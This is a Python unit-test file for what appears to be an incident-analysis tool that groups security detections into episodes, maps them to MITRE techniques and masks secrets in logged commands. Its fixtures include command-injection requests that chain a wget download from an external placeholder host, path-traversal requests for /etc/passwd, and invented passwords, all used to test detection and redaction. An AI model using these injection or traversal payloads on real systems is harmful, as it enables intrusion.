        for p in (service, auto):
            self.assertNotIn("web roots", p[3])
        self.assertEqual(incident.PHASE[incident.phase_of({"rule": "web.shell"})][2], "T1505.003")


class IndicatorGroupsTest(unittest.TestCase):
    def test_values_held_by_the_same_steps_share_one_row(self):
        # field digest: 665 indicator rows, 261 of them held by the same two steps
        from voyager.analyzers import incident
        e1, e2 = {"n": "E1"}, {"n": "E2"}
        inds = {("ip", "203.0.113.9"): {"ts": [5], "steps": [e1, e2]},
                ("ip", "198.51.100.1"): {"ts": [2], "steps": [e1, e2]},
                ("url", "http://example.org/a"): {"ts": [3], "steps": [e2]}}
        self.assertEqual(incident.indicator_groups(inds),
                         [(("E1", "E2"), "ip", 2, 5, ["198.51.100.1", "203.0.113.9"]),
                          (("E2",), "url", 3, 3, ["http://example.org/a"])])


class ShellCommandTest(unittest.TestCase):
    def test_commands_only_seen_as_processes_are_not_called_injection(self):
        # field digest v13: processes running curl through /bin/sh read "How it started: Command injection"; a process
        # record shows a command that ran, not one injected through a request
        from voyager.analyzers import incident
        proc = json.dumps({"ID": "1764590000.1:4", "SYSCALL": {"exe": "/bin/sh", "pid": 7}, "EXECVE": {"argc": 3, "ARGV": [
            "/bin/sh", "-c", "curl -s -u CORP\\jdoe:Winter2026x https://example.org/"]}})
        req = f"GET /cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"

        def f(i, hits):
            return {"id": f"d{i}", "rule": "web.cmd", "title": "Command injection", "source": "os", "t0": 100 * i,
                    "t1": None, "count": len(hits), "sev": "high", "criterion": "", "detail": "", "hits": hits}
        res = {"hits": [{"t": 100, "host": "app-01", "raw": proc}, {"t": 200, "host": "web-01", "raw": req}],
               "findings": [f(1, [0]), f(2, [1])]}
        steps = incident.build(res, set())["steps"]
        self.assertEqual([s["f"]["title"] for s in steps], ["Shell command", "Command injection"])
        self.assertEqual(res["findings"][0]["title"], "Command injection")      # the analyzer's own result is kept

    def test_one_rule_is_one_criterion_under_both_titles(self):
        # synthetic render, 11.18: Scope listed "Criterion: Command injection" and "Criterion: Shell command" with the
        # same text
        from voyager.analyzers import incident
        proc = json.dumps({"ID": "1764590000.1:4", "SYSCALL": {"exe": "/bin/sh", "pid": 7}, "EXECVE": {"argc": 3, "ARGV": [
            "/bin/sh", "-c", "curl -s https://example.org/"]}})
        req = f"GET /cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"
        res = {"hits": [{"t": 100, "host": "app-01", "raw": proc}, {"t": 200, "host": "web-01", "raw": req}],
               "findings": [{"id": f"d{i}", "rule": "web.cmd", "title": "Command injection", "source": "os",
                             "t0": 100 * i, "t1": None, "count": 1, "sev": "high", "criterion": "a shell chained",
                             "detail": "", "hits": [i - 1]} for i in (1, 2)]}
        crit = [(k, v) for k, v in incident.scope(res, incident.build(res, set())) if k.startswith("Criterion")]
        self.assertIn(("Criterion: Command injection, Shell command", "a shell chained."), crit)
        self.assertEqual([k for k, _ in crit if "Shell command" in k or "Command injection" in k],
                         ["Criterion: Command injection, Shell command"])


class SameEventsTest(unittest.TestCase):
    def test_detections_matching_the_same_events_are_one_episode(self):
        # field digest: an IDS alert, a command and a credential were the same requests, told as one step leading to
        # the next "0 s later" with a list of shared addresses; spec R6: they are one episode
        from voyager.analyzers import incident
        raw = f'POST /v1/x HTTP/1.1 {{"q":"a; wget http://{EXT}/x.sh","password":"hunter22"}}'
        other = f'GET /y?z=1 HTTP/1.1 from {EXT}'

        def f(i, rule, title, hits):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": "web", "t0": 100, "t1": 200, "count": len(hits),
                    "sev": "high", "criterion": "", "detail": "", "hits": hits}
        res = {"hits": [{"t": 100, "host": "web-01", "raw": raw}, {"t": 200, "host": "web-01", "raw": raw},
                        {"t": 150, "host": "web-01", "raw": other}],
               "findings": [f(1, "web.cmd", "Command injection", [0, 1]), f(2, "leak.secret", "Credential in clear", [1, 2])]}
        from voyager.analyzers.incident import episodes
        model = incident.build(res, set())
        eps = incident.episodes_of(res, model)["all"]
        self.assertEqual(len(eps), 1, [e["what"] for e in eps])
        self.assertEqual([s["f"]["title"] for s in episodes.steps_of(eps[0])],
                         ["Command injection", "Credential in clear"])


class NoLinkTest(unittest.TestCase):
    def test_earliest_sign_when_nothing_links(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        src = Path(tmp) / "src"
        build_case(src)
        ed = Path(tmp) / "case"
        stream_copy(src, ed)
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        md = (out / "incident_report.md").read_text(encoding="utf-8")
        sit = md[md.find("## What happened"):md.find("## Timeline")].replace("**", "")
        self.assertIn("How it started: ", sit)                           # Z: the scenario's first episode
        self.assertNotIn("most likely led to", md)
        # generic: build_case has 2 profiled sources not pulled, so unseen categories report "Not fully checked"
        self.assertIn("Not fully checked: commands, credentials in clear, data taken out", sit)
        self.assertNotIn("Not seen:", sit)
        self.assertNotIn("Commands:", sit)

    def test_a_detection_spread_over_the_period_is_not_how_it_started(self):
        # owner, shapes #1, 2026-12-10: "the initial entry makes no sense": Path traversal seen over the whole period
        # (thousands of events across weeks) was told as the entry point that later steps linked back to
        from voyager.analyzers import incident
        H = 3600

        def step(i, rule, title, t0, t1, hits):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": "web", "t0": t0 * H, "t1": t1 * H,
                    "count": len(hits), "sev": "high", "criterion": "", "detail": "", "hits": hits}
        res = {"period": [0, 600 * H - 1],
               "hits": [{"t": 2 * H, "host": "web-01", "raw": "GET /../../etc/passwd HTTP/1.1"},
                        {"t": 590 * H, "host": "web-01", "raw": "GET /../../etc/passwd HTTP/1.1"},
                        {"t": 369 * H, "host": "web-01", "raw": f"GET /x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"},
                        {"t": 370 * H, "host": "web-01", "raw": f"GET /x.sh HTTP/1.1 from {EXT}"}],
               "findings": [step(0, "web.traversal", "Path traversal", 2, 590, [0, 1]),
                            step(1, "web.cmd", "Command injection", 369, 369, [2]),
                            step(2, "web.sqli", "SQL injection", 370, 370, [3])]}
        model = incident.build(res, set())
        start = dict(incident.summary(res, model))["How it started"]
        self.assertIn("Command injection", start)
        self.assertNotIn("Path traversal", start)
        crit = dict(incident.scope(res, model))["Criterion: Not linked and baseline"]
        self.assertIn("at least half the period", crit)

    def test_each_action_names_its_steps_and_hosts(self):
        # field digest v21: "Rotate every credential and key that appeared in clear" left the reader to find which
        # steps and hosts each action is about
        from voyager.analyzers import incident

        def step(i, rule, title, host, t):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": "web", "t0": t, "t1": t, "count": 1,
                    "sev": "high", "criterion": "", "detail": "", "hits": [i]}
        res = {"hits": [{"t": 100, "host": "web-01", "raw": "password=Winter2026x"},
                        {"t": 200, "host": "app-01", "raw": f"GET /x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"}],
               "findings": [step(0, "leak.secret", "Credential in clear", "web-01", 100),
                            step(1, "web.cmd", "Command injection", "app-01", 200)]}
        model = incident.build(res, set())
        incident.episodes_of(res, model)
        acts = incident.actions(model)
        self.assertIn(("Credential access (E1 on web-01)",), [(k,) for k, _ in acts])
        self.assertIn(("Execution (E2 on app-01)",), [(k,) for k, _ in acts])

    def test_changes_are_episodes_holding_the_detections_inside_them(self):
        # owner, shapes #1, 2026-12-10: the activity centres on when new logs appeared and a window that stayed very
        # active; "16 sources started or spiked; they are not attack patterns" hid that steps 1-8 came from them.
        # Spec R6: each change is an episode; a detection inside its window in its source is part of it
        from voyager.analyzers import incident
        from voyager.analyzers.incident import episodes
        H = 3600

        def new(src, h, active=1):
            return {"id": src, "rule": "timeline.new", "title": "New source", "source": src, "t0": h * H,
                    "t1": 600 * H - 1, "count": 7, "sev": "medium", "criterion": "", "detail": "", "active": active}

        def step(i, rule, title, src, h):
            return {"id": f"d{i}", "rule": rule, "title": title, "source": src, "t0": h * H, "t1": None, "count": 1,
                    "sev": "high", "criterion": "", "detail": "", "hits": [i]}
        res = {"period": [0, 600 * H - 1],
               "windows": {
                   "vault": {"values": [{"typ": "host", "value": "vault-01", "new": True, "driver": True}],
                             "drivers": [], "others": 0, "new": 0},
                   "logs": {"values": [{"typ": "host", "value": "web-01", "new": True, "driver": True}],
                            "drivers": [], "others": 0, "new": 0},
               },
               "hits": [{"t": 245 * H + 960, "host": "vault-01", "raw": "password=Winter2026x"},
                        {"t": 369 * H, "host": "web-01", "raw": f"GET /x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"}],
               "findings": [new("vault", 245), new("syslog", 263), new("nginx", 263), new("waf", 263),
                            new("audit", 360), new("logs", 369, active=161), new("late", 532, active=68),
                            step(0, "leak.secret", "Credential in clear", "vault", 245),
                            step(1, "web.cmd", "Command injection", "logs", 369)]}
        model = incident.build(res, set())
        eps = incident.episodes_of(res, model)["all"]
        self.assertEqual([e["kind"] for e in eps], ["change"] * 7)
        held = {e["source"]: [s["f"]["title"] for s in episodes.steps_of(e) if s["f"]["rule"] in ("leak.secret",
                                                                                                    "web.cmd")]
                for e in eps}
        self.assertEqual(held["vault"], ["Credential in clear"])
        self.assertEqual(held["logs"], ["Command injection"])
        self.assertEqual(held["syslog"], [])

    def test_headline_references_only_the_listed_scenario(self):
        from voyager.analyzers.incident import workspace

        def episode(n, title):
            return {"n": n, "kind": "detection", "inside": [], "what": title,
                    "obj": {"f": {"rule": "web.cmd", "title": title}}}

        ep = {"groups": [[episode("E1", "Process started"), episode("E3", "File written")],
                         [episode("E2", "Unrelated activity")]]}
        para = workspace.what_happened_narrative({}, {}, {}, ep)
        assert "Process started -> File written (E1, E3)" in para

    def test_summary_names_unmeasured_parts_without_repeating_sources(self):
        from unittest.mock import patch

        from voyager.analyzers import incident
        from voyager.analyzers.incident import behaviour

        scan = behaviour._scan_bins_ro(None, set(), [])
        scan.update(unmeasured_role_sources=["activity"], unmeasured_seq_sources=["activity"], dir_stats_rows=[{
            "label": "activity", "tag": "", "stopped_early": False, "measured": 0, "no_role": 3, "parse_errors": 0,
        }])
        model = {"steps": [], "context": [], "creds": []}
        with patch.object(behaviour.bins, "_scan_bins_ro", return_value=scan):
            measured = behaviour.build_behaviour_and_hypotheses(None, {}, model, {})
        line = dict(incident.scope({"behaviour": measured}, model))["Coverage: behaviour"]
        assert line == "role and sequence order not fully measured."

    def test_change_step_only_cites_credentials_from_its_own_host_and_source(self):
        from voyager.analyzers import incident

        def finding(fid, rule, source, hits):
            return {"id": fid, "rule": rule, "title": fid, "source": source, "t0": 100, "t1": 110,
                    "count": len(hits), "sev": "high", "criterion": "", "detail": "", "hits": hits}

        res = {
            "period": [0, 1000],
            "windows": {"Busy window": {"values": [
                {"typ": "host", "value": "a.example", "new": True, "driver": True},
            ], "drivers": [], "others": 0, "new": 0}},
            "hits": [
                {"t": 102, "host": "a.example", "raw": "password=Invented-A-19!"},
                {"t": 104, "host": "b.example", "raw": "password=Invented-B-29!"},
                {"t": 106, "host": "a.example", "raw": "password=Invented-C-39!"},
            ],
            "findings": [finding("Busy window", "timeline.busy", "activity", []),
                         finding("Credential detection", "leak.secret", "activity", [0, 1]),
                         finding("Other source detection", "leak.secret", "separate", [2])],
        }
        model = incident.build(res, set())
        change = next(e for e in incident.episodes_of(res, model)["all"] if e["kind"] == "change")
        assert len(model["creds"]) == 3
        assert [x[2] for x in incident._line(change)[0] if isinstance(x, tuple) and x[1].startswith("#cred-")] == ["K1"]

    def test_change_credential_uses_protected_normalized_hit_subject(self):
        from voyager.analyzers import incident

        for subject, fragment, expected in (
                ("corp-reader", "user=corp-reader", ["K1"]),
                ("corp-reader", "user%3Dcorp-reader", ["K1"]),
                ("reader@example.com", "email%3Dreader%40example.com", ["K1"]),
                ("corp-reader", "password=corp-reader", [])):
            with self.subTest(fragment=fragment):
                base = {"source": "audit", "value": subject, "count": 1,
                        "sev": "high", "criterion": "", "detail": ""}
                change = dict(base, id="busy", title="Busy", rule="timeline.busy", t0=100, t1=110, hits=[])
                detection = dict(base, id="leak", title="Exposure", rule="leak.secret", t0=102, t1=102, hits=[0])
                raw = fragment if not expected else fragment + " password=Invented-A-19!"
                res = {"period": [0, 1000], "findings": [change, detection],
                       "hits": [{"t": 102, "host": "a.example", "raw": raw}]}
                model = incident.build(res, set())
                episode = next(e for e in incident.episodes_of(res, model)["all"] if e["kind"] == "change")
                assert episode["inside"]
                assert len(model["creds"]) == 1
                assert [r["n"] for r in episode["creds"]] == expected

    def test_folded_credentials_require_opening_time_source_host_and_subject(self):
        from voyager.analyzers import incident

        for t, host, user, source, expected in (
                (105, "a.example", "corp-reader", "audit", ["K1", "K2"]),
                (105, "b.example", "corp-reader", "audit", ["K1"]),
                (105, "a.example", "corp-other", "audit", ["K1"]),
                (105, "a.example", "corp-reader", "other", ["K1"]),
                (115, "a.example", "corp-reader", "audit", ["K1"])):
            with self.subTest(t=t, host=host, user=user, source=source):
                base = {"rule": "leak.secret", "value": "corp-reader", "source": "audit", "idx": "logs",
                        "st": "audit", "sev": "high", "criterion": "", "detail": ""}
                opening = dict(base, id="opening", title="Exposure", t0=100, t1=110, count=1, hits=[0])
                folded = dict(base, id="folded", title="Exposure repeated", t0=100, t1=max(t, 110), count=2, hits=[0, 1])
                res = {"period": [0, 1000], "findings": [opening, folded], "hits": [
                    {"t": 101, "host": "a.example", "idx": "logs", "st": "audit",
                     "raw": "user=corp-reader password=Invented-A-19!"},
                    {"t": t, "host": host, "idx": "logs", "st": source,
                     "raw": f"user%3D{user} password=Invented-B-29!"}]}
                model = incident.build(res, set())
                episode, = incident.episodes_of(res, model)["all"]
                assert len(episode["inside"]) == 1
                assert [r["n"] for r in model["creds"]] == ["K1", "K2"]
                assert [r["n"] for r in episode["creds"]] == expected

    def test_context_only_action_does_not_point_at_steps(self):
        # generic: an investigation with spikes but no attack steps has no "steps above" to blame
        from voyager.analyzers.incident import actions
        acts = dict(actions({"steps": [], "phases": [], "context": [{"n": "E1"}]}))
        self.assertEqual(list(acts), ["New sources and spikes (E1)"])
        self.assertNotIn("above", acts["New sources and spikes (E1)"])

    def test_empty_store_still_writes_a_report(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "case"
        ed.mkdir()
        (ed / "case.json").write_text(json.dumps({"seeds": []}), encoding="utf-8")
        out = Path(tmp) / "out"
        out.mkdir()
        an = analyzers.discover(None)["incident"]
        lines = []
        an.analyze(an.events(ed), out, {"entities_dir": str(ed), "log": lines.append})
        self.assertIn("No detections", (out / "incident_report.md").read_text(encoding="utf-8"))
        joined = "\n".join(lines)
        for marker in ("Stage 1/7", "Stage 2/7", "Stage 3/7", "Stage 4/7", "Stage 5/7",
                       "Stage 6/7", "Workbook sheet 'Logon events'", "Stage 7/7",
                       "Workspace: PowerShell & Win", "Workspace: Kerberos & Auth",
                       "Incident report complete"):
            self.assertIn(marker, joined)


class FollowupAuditTest(unittest.TestCase):
    """The audit of 5c75991 (#77-#80): each break as the issue reproduced it, through both maskers and the sinks."""

    FORMS = ("plain", "base64", "url")

    def both(self, raw):
        from voyager import pivot_graph
        from voyager.analyzers import incident
        return {"mask": incident.mask(raw), "redact": pivot_graph.redact(raw)}

    def sinks(self, records, form):
        """The Markdown report and the workbook's text of Windows records pulled in one form."""
        import base64
        import zipfile
        from urllib.parse import quote

        from voyager import common, mapper_store
        t0 = common.to_epoch("2026-10-20T08:00:00Z")

        def wire(raw):
            if form == "base64":
                return "base64:" + base64.b64encode(raw.encode()).decode("ascii")
            return quote(raw, safe="") if form == "url" else raw
        events = [{"_time": t0 + dt, "host": "host01.example.net", "sourcetype": "corp:win", "index": "main",
                   "_raw": wire(json.dumps(rec))} for dt, rec in records]
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, True)
        ed, out = tmp / "entities", tmp / "out"
        d = ed / "seeds" / "01_k" / "raw" / "a"
        d.mkdir(parents=True)
        out.mkdir()
        sink = mapper_store.RawSink(ed, d, {"index": "main", "sourcetype": "corp:win"})
        w = {"n": 1, "earliest": int(t0 - 60), "latest": int(t0 + 600)}
        try:
            sink.begin(w)
            sink.rows(events)
            sink.commit(w, len(events))
        finally:
            sink.close()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        md = (out / "incident_report.md").read_text(encoding="utf-8")
        book = []
        for x in out.rglob("*.xlsx"):
            with zipfile.ZipFile(x) as z:
                book += [z.read(n).decode("utf-8", "replace") for n in z.namelist() if n.endswith(".xml")]
        return md, "\n".join(book)

    @staticmethod
    def service(dt, image):
        return dt, {"winlog": {"event_id": 7045, "computer_name": "host01.example.net", "event_data": {
            "ServiceName": "ExampleUpdater", "ImagePath": image, "ServiceType": "user mode service",
            "StartType": "auto start", "AccountName": "LocalSystem"}}}

    @staticmethod
    def task(dt):
        return dt, {"winlog": {"event_id": 4698, "computer_name": "host01.example.net", "event_data": {
            "SubjectUserName": "alice", "SubjectDomainName": "EXAMPLE", "SubjectLogonId": "0x1234",
            "TaskName": "\\ExampleRefresh"}}}

    # -- #77 ---------------------------------------------------------------------------------------------------------
    def test_77_a_scheduled_task_is_its_own_technique_never_a_web_shell(self):
        from voyager.analyzers import incident
        task = incident.PHASE[incident.phase_of({"rule": "win.task"})]
        self.assertEqual(task[1:3], ("Persistence", "T1053.005"))
        for word in ("action", "author", "trigger"):
            self.assertIn(word, task[3])
        self.assertNotIn("web roots", task[3])
        self.assertTrue(incident.is_command_step({"phase": task[0], "f": {"rule": "ps.persistence"}}))
        md, _ = self.sinks([self.task(10), self.service(20, "C:\\Example\\updater.exe")], "plain")
        self.assertIn("T1053.005", md)
        self.assertNotIn("web roots", md)
        changes = next(x for x in md.splitlines() if x.startswith("- **System / directory changes**"))
        self.assertIn("Scheduled task created", changes)

    # -- #78 ---------------------------------------------------------------------------------------------------------
    def test_78_a_quoted_value_is_masked_whole_also_json_escaped(self):
        plain = 'tool --password "quoted MarkerI" run --token MarkerJ'
        for raw in (plain, json.dumps({"ImagePath": plain})):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertNotIn("Marker", got)
                    self.assertIn(" run --token ", got)
        for form in self.FORMS:
            with self.subTest(form=form):
                md, book = self.sinks([self.service(10, plain)], form)
                self.assertIn("ExampleUpdater", md)  # a wrapped record is shown as the record it wraps (#83)
                self.assertIn("ExampleUpdater", book)
                self.assertNotIn("Marker", md)
                self.assertNotIn("Marker", book)

    # -- #79 ---------------------------------------------------------------------------------------------------------
    def test_79_a_short_password_option_is_told_by_its_own_command(self):
        for raw, secrets, kept in (
                ("tool -u alice --token MarkerA --password MarkerB -p MarkerC", ("MarkerA", "MarkerB", "MarkerC"),
                 "tool -u alice --token "),
                ("tool -p MarkerC -u alice", ("MarkerC",), " -u alice"),
                ("tool --user=alice -p MarkerD", ("MarkerD",), "tool --user=alice -p "),
                ("tool --username alice -p MarkerE", ("MarkerE",), "--username alice -p "),
                ("sshpass -p 123456 ssh bob@host01", ("123456",), "sshpass -p "),
                ("tool -u alice\nssh -p 8080 host01", (), "ssh -p 8080 host01"),
                ("tool -u alice; ssh -p 8080 host01", (), "ssh -p 8080 host01"),
                ("tool -u alice && ssh -p 8080 host01", (), "ssh -p 8080 host01"),
                ("run -u alice -p 8080:80 image01", (), "-p 8080:80 image01"),
                ("run -u alice -p 8080 image01", (), "-p 8080 image01")):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    for s in secrets:
                        self.assertNotIn(s, got)
                    self.assertIn(kept, got)
                    if not secrets:
                        self.assertEqual(got, raw)
        for form in self.FORMS:
            with self.subTest(form=form):
                md, book = self.sinks([self.service(10, "tool -u alice --token MarkerA --password MarkerB "
                                                        "-p MarkerC")], form)
                self.assertNotIn("Marker", md + book)

    # -- #80 ---------------------------------------------------------------------------------------------------------
    def test_80_an_empty_assignment_masks_nothing_and_keeps_the_next_option(self):
        for raw in ("tool --token= --port 443", "tool password= --port 443", "tool --token= -v"):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertEqual(got, raw)
        for name, got in self.both("tool --token= MarkerK run").items():
            with self.subTest(by=name):
                self.assertNotIn("MarkerK", got)            # a spaced value is still a value

    # -- round 2 of #78 and #79 ----------------------------------------------------------------------------------------
    ASSIGNED = ('tool --password="quoted MarkerC" --token MarkerD', "tool --api-key=MarkerG run",
                "tool -p=MarkerA --user=alice", "tool --username alice -p=MarkerB",
                "sshpass -p 123456 ssh -p 8080 example.net", "tool --token=****MarkerL run",
                "tool --token REDACTEDMarkerM run")

    def test_84_only_a_whole_placeholder_counts_as_already_masked(self):
        for raw, secret, kept in (("tool --token=****MarkerL run", "MarkerL", " run"),
                                  ("tool --token REDACTEDMarkerM run", "MarkerM", " run")):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertNotIn(secret, got)
                    self.assertIn(kept, got)
        for raw in ('tool -u alice -p="8080"', "tool --token=**** run", "tool --token REDACTED run"):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertNotIn("Marker", got)
                    if name == "redact" or "8080" in raw:
                        self.assertEqual(got, raw)

    def test_78_an_assigned_value_is_masked_whole_before_any_field_rule(self):
        plain = 'tool --password="quoted MarkerC" --token MarkerD'
        for raw in (plain, json.dumps({"ImagePath": plain}), "tool --api-key=MarkerG run"):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertNotIn("Marker", got)
                    self.assertIn("tool --", got)

    def test_79_an_assigned_short_option_follows_the_spaced_rules(self):
        for raw, secret, kept in (("tool -p=MarkerA --user=alice", "MarkerA", " --user=alice"),
                                  ("tool --username alice -p=MarkerB", "MarkerB", "--username alice -p="),
                                  ("sshpass -p 123456 ssh -p 8080 example.net", "123456", "ssh -p 8080 example.net")):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertNotIn(secret, got)
                    self.assertIn(kept, got)
        for raw in ("run -u alice -p=8080 image01", "ssh -p 8080 example.net"):
            for name, got in self.both(raw).items():
                with self.subTest(raw=raw, by=name):
                    self.assertEqual(got, raw)

    def test_round_2_no_marker_reaches_the_report_or_the_workbook(self):
        records = [self.service(10 * (i + 1), raw) for i, raw in enumerate(self.ASSIGNED)]
        for form in self.FORMS:
            with self.subTest(form=form):
                md, book = self.sinks(records, form)
                self.assertIn("ExampleUpdater", md)
                self.assertIn("ExampleUpdater", book)
                # the one place values are shown in clear is the local report's Credentials found table
                head, _, rest = md.partition("\n## Credentials found")
                nxt = rest.find("\n## ")
                outside = head + (rest[nxt:] if nxt >= 0 else "")
                self.assertNotIn("Marker", outside + book)
                self.assertNotIn("123456", outside + book)


class SudoWorkingDirectoryReportTest(unittest.TestCase):
    """#95 end to end: the Linux fixture's RFC 5424 sudo record, pulled plain, URL-encoded or Base64-wrapped, gives
    no credential row for its working directory."""

    def report(self, form):
        import base64
        from urllib.parse import quote

        from voyager import common, mapper_store
        line = json.loads((Path(__file__).parent / "fixtures" / "linux" / "records.json")
                          .read_text(encoding="utf-8"))["sudo"]
        raw = {"plain": line, "url": quote(line, safe=""),
               "base64": "base64:" + base64.b64encode(line.encode()).decode("ascii"),
               "container": json.dumps({"log": line + "\n", "stream": "stdout"})}[form]
        t0 = common.to_epoch("2026-03-05T07:02:02Z")
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, True)
        ed, out = tmp / "entities", tmp / "out"
        d = ed / "seeds" / "01_k" / "raw" / "a"
        d.mkdir(parents=True)
        out.mkdir()
        sink = mapper_store.RawSink(ed, d, {"index": "main", "sourcetype": "corp:auth"})
        w = {"n": 1, "earliest": int(t0 - 60), "latest": int(t0 + 60)}
        try:
            sink.begin(w)
            sink.rows([{"_time": t0, "host": "exec.example.net", "sourcetype": "corp:auth", "index": "main",
                        "_raw": raw}])
            sink.commit(w, 1)
        finally:
            sink.close()
        an = analyzers.discover(None)["incident"]
        an.analyze(an.events(ed), out, {"entities_dir": str(ed)})
        return (out / "incident_report.md").read_text(encoding="utf-8")

    def test_the_fixture_sudo_working_directory_is_no_credential(self):
        for form in ("plain", "url", "base64", "container"):
            with self.subTest(form=form):
                md = self.report(form)
                self.assertNotIn("K1", md)
                self.assertNotIn("/home/alice", md[md.find("## Credentials found"):] if "## Credentials found" in md
                                 else "")
                self.assertNotIn("root password", md.lower())


if __name__ == "__main__":
    unittest.main()
